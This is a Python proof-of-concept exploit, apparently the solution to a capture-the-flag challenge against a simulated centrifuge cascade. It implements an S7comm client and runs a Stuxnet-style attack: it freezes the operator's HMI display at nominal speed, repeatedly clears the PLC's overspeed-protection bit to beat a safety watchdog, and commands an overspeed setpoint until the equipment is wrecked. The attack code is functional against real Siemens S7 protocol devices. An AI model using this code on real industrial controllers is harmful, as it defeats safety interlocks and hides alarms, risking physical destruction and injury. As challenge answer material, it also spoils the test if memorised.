#!/usr/bin/env python3
"""
PoC for Cascade Hall A-14 (staff / authorized-testing only; scoped to the
challenge simulator). Hand-rolled S7comm client (TPKT/COTP/S7), stdlib only.
python-snap7 works too; this avoids the native libsnap7 dependency.

Usage: python3 exploit.py <host> [s7_port=102] [http_port=8191]

Stuxnet-style chain:
  1. COTP connect + S7 setup-communication, read DB10 to learn the layout.
  2. Freeze the operator view (DB10.DBB4 bit1=1) while the rotor still reads
     nominal, so the HMI keeps showing ~1064 Hz (Manipulation of View).
  3. Clear the overspeed-protection bit (DB10.DBB4 bit0=0) and command an
     overspeed setpoint (DB10.DBW0=1800). The SFB watchdog re-asserts the
     protection bit every ~2 s, so the write must be LOOPED to hold it clear
     (Manipulation of Control vs. a safety reset).
  4. Real rotor speed exceeds 1410 Hz with no operator alarm; after 15 s of
     cumulative overspeed the cascade is wrecked and the flag is released.
"""
import socket
import struct
import os
import sys
import time
import urllib.request
import json

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
S7_PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 102
HTTP = int(sys.argv[3]) if len(sys.argv) > 3 else 8191
DB = 10 + int(os.environ["CODE"]) % 6


class S7:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=15)
        self.ref = 1
        self._cotp_connect()
        self._setup()

    def _send_tpkt(self, payload):
        time.sleep(0.3)  # stay under the PLC rate gate
        self.s.sendall(bytes([0x03, 0x00]) + struct.pack(">H", len(payload) + 4) + payload)

    def _recv_tpkt(self):
        hdr = self._recvn(4)
        total = struct.unpack(">H", hdr[2:4])[0]
        return self._recvn(total - 4)

    def _recvn(self, n):
        b = b""
        while len(b) < n:
            c = self.s.recv(n - len(b))
            if not c:
                raise ConnectionError
            b += c
        return b

    def _cotp_connect(self):
        params = bytes([0xC0, 0x01, 0x0A, 0xC1, 0x02, 0x01, 0x00, 0xC2, 0x02, 0x01, 0x02])
        cr = bytes([6 + len(params), 0xE0, 0x00, 0x00, 0x00, 0x01, 0x00]) + params
        self._send_tpkt(cr)
        self._recv_tpkt()

    def _s7(self, params, data=b""):
        self.ref += 1
        s7 = struct.pack(">BBHHHH", 0x32, 0x01, 0, self.ref, len(params), len(data)) + params + data
        self._send_tpkt(bytes([0x02, 0xF0, 0x80]) + s7)
        return self._recv_tpkt()

    def _setup(self):
        self._s7(struct.pack(">BBHHH", 0xF0, 0x00, 1, 1, 0x03C0))

    def read(self, start, size):
        item = bytes([0x12, 0x0A, 0x10, 0x02]) + struct.pack(">H", size) + \
            struct.pack(">H", getattr(self, 'db', DB)) + bytes([0x84]) + bytes([(start * 8) >> 16 & 0xFF,
                                                           (start * 8) >> 8 & 0xFF, (start * 8) & 0xFF])
        resp = self._s7(bytes([0x04, 0x01]) + item)
        # locate COTP+S7 ack data: resp = [02 F0 80][S7 ack...]; data after params
        s7 = resp[3:]
        param_len = struct.unpack(">H", s7[6:8])[0]
        data = s7[12 + param_len:]
        # data item: FF 04 len2 payload
        return data[4:4 + size]

    def write(self, start, payload):
        n = len(payload)
        item = bytes([0x12, 0x0A, 0x10, 0x02]) + struct.pack(">H", n) + \
            struct.pack(">H", getattr(self, 'db', DB)) + bytes([0x84]) + bytes([(start * 8) >> 16 & 0xFF,
                                                           (start * 8) >> 8 & 0xFF, (start * 8) & 0xFF])
        ditem = bytes([0x00, 0x04]) + struct.pack(">H", n * 8) + payload
        if len(ditem) % 2:
            ditem += b"\x00"
        self._s7(bytes([0x05, 0x01]) + item, ditem)


def http(path):
    try:
        with urllib.request.urlopen(f"http://{HOST}:{HTTP}{path}", timeout=5) as r:
            return json.loads(r.read())
    except urllib.error.HTTPError as e:
        return json.loads(e.read())


def heartbeat():
    """Keep the vibration monitor (port 1102) fed: any S7 read resets its timer."""
    import threading
    def run():
        v = S7(HOST, int(os.environ.get("VIB_PORT", "1102")))
        v.db = 20
        while True:
            v.read(0, 2)
            time.sleep(1.0)
    threading.Thread(target=run, daemon=True).start()


def main():
    heartbeat()
    c = S7(HOST, S7_PORT)
    db = c.read(0, 10)
    print("[*] DB10:", db.hex(), "setpoint", struct.unpack(">H", db[0:2])[0], "flags", hex(db[4]))

    # Freeze the view while still nominal: set bit1, keep bit0 for this instant.
    c.write(4, bytes([0x03]))
    print("[+] operator view frozen at nominal")

    while True:
        # Hold protection cleared (bit0=0) + freeze (bit1=1), command overspeed.
        c.write(0, struct.pack(">H", 1800))
        c.write(4, bytes([0x02]))
        d = http("/api/hmi")
        gt, sc = d["_ground_truth"], d["scorer"]
        print(f"    actual={gt['rotor_hz_actual']}Hz hmi={d['operator_view']['rotor_hz']}Hz "
              f"alarm={d['operator_view']['overspeed_alarm']} prot={gt['overspeed_protection']} "
              f"damage={sc['damage_s']}/15")
        if sc["solved"]:
            break
        time.sleep(0.3)

    print("[+] FLAG:", http("/api/flag").get("flag"))


if __name__ == "__main__":
    main()
